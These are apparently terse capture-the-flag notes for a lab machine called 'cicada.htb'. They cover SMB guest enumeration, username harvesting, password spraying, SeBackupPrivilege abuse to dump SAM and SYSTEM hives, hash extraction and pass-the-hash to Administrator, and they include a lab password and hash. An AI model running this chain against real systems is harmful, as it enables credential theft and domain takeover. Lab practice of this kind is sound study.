crackmapexec smb cicada.htb -u 'guest' -p '' --shares

impacket-lookupsid guest@10.129.161.75 -no-pass

impacket-lookupsid 'cicada.htb/guest'@cicada.htb -no-pass | grep 'SidTypeUser' | sed 's/.*\\\(.*\) (SidTypeUser)/\1/' > users.txt

spray default pass 

crackmapexec smb cicada.htb -u users.txt -p 'Cicada$M6Corpb*@Lp#nZp!8'
crackmapexec smb cicada.htb -u michael.wrightson -p 'Cicada$M6Corpb*@Lp#nZp!8' -- users

SeBackupPriv

*Evil-WinRM* PS C:\Users\emily.oscars.CICADA\Desktop> reg save hklm\sam sam
The operation completed successfully.

*Evil-WinRM* PS C:\Users\emily.oscars.CICADA\Desktop> reg save hklm\system system
The operation completed successfully.

*Evil-WinRM* PS C:\Users\emily.oscars.CICADA\Desktop> download sam
Info: Download successful!
*Evil-WinRM* PS C:\Users\emily.oscars.CICADA\Desktop> download system

└─$ impacket-secretsdump -sam sam -system system local  

└─$ impacket-psexec Administrator@10.129.161.75 -hashes aad3b435b51404eeaad3b435b51404ee:2b87e7c93a3e8a0ea4a581937016f341
